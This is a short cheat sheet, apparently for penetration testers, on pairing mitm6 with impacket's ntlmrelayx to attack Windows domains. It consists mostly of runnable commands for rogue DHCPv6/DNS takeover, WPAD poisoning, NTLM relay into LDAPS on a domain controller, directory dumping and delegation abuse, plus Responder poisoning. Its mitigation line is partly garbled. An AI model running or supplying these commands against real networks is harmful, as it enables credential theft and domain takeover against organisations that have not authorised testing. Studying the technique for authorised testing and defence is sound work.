# Introduction
+ mitm6 performs an IPv6 DHCPv6/DNS takeover against a Windows network — Windows boxes happily configure themselves over IPv6 even on v4-only LANs.
+ It assigns the attacker's host as DNS server via a rogue DHCPv6 server, then answers name queries (claiming `wpad` and the domain) for targeted hosts.
+ Pairs with impacket's `ntlmrelayx.py` to relay captured NTLM authentications into LDAP/SMB/IMAP — e.g. dumping the directory or delegating yourself to the DC.

# Commands
1. **Start the rogue DHCPv6/DNS attack against one domain:**
```bash
$ sudo mitm6 -d corp.local
```
+ limit to the target domain so you don't disrupt neighboring hosts.

2. **In a second terminal, relay captured auths into LDAPS on the DC:**
```bash
$ sudo ntlmrelayx.py -6 -wh wpad -t ldaps://dc01.corp.local
```
+ `-6` makes ntlmrelayx listen for IPv6 traffic, `-wh wpad` tells clients to use our WPAD, `-t` is the relay target.

3. **Relay straight into a directory dump when a privileged user connects:**
```bash
$ sudo ntlmrelayx.py -6 -wh wpad -t ldaps://dc01.corp.local --no-da --no-acl
```
+ `--no-da/--no-acl` grab the low-hanging fruit instead of full Domain Admin escalation.

4. **Abuse resource-based constrained delegation — own a computer object that can delegate to the DC:**
```bash
$ sudo ntlmrelayx.py -6 -wh wpad -t ldaps://dc01.corp.local --delegate-access
```

5. **Downgrade-style pair: run Responder at the same time for IPv4 poison while mitm6 covers IPv6:**
```bash
$ sudo responder -I eth0 -v
```

## Options
+ *-d*   : domain(s) to attack (FQDN, repeatable) — strongly recommended over attacking all.
+ *-i*   : interface to bind.
+ *-e*   : domains to exclude from the attack.
+ *-hw*  : host name claimed for WPAD poisoning (default `wpad`).
+ *-v*   : verbose output of DHCPv6 / DNS events.

## Notes
+ On Kali: `apt install mitm6`; generally `pip install mitm6` (Python3 + scapy + dnslib).
+ On Arch: install via AUR (`yay -S mitm6`) or `pip install mitm6`.
+ Requires root — it speaks DHCPv6 and binds DNS ports directly on the wire.
+ Disable LLMNR/NBT-NS and IPv6 (or block rogue DHCPv6 with "DHCPv6 guard" /igmp/Zen switch options) as the standard mitigation.
+ Clean up: hosts hold the rogue DNS config until they renew DHCP — reboot affected clients or restart their network stack after a test.
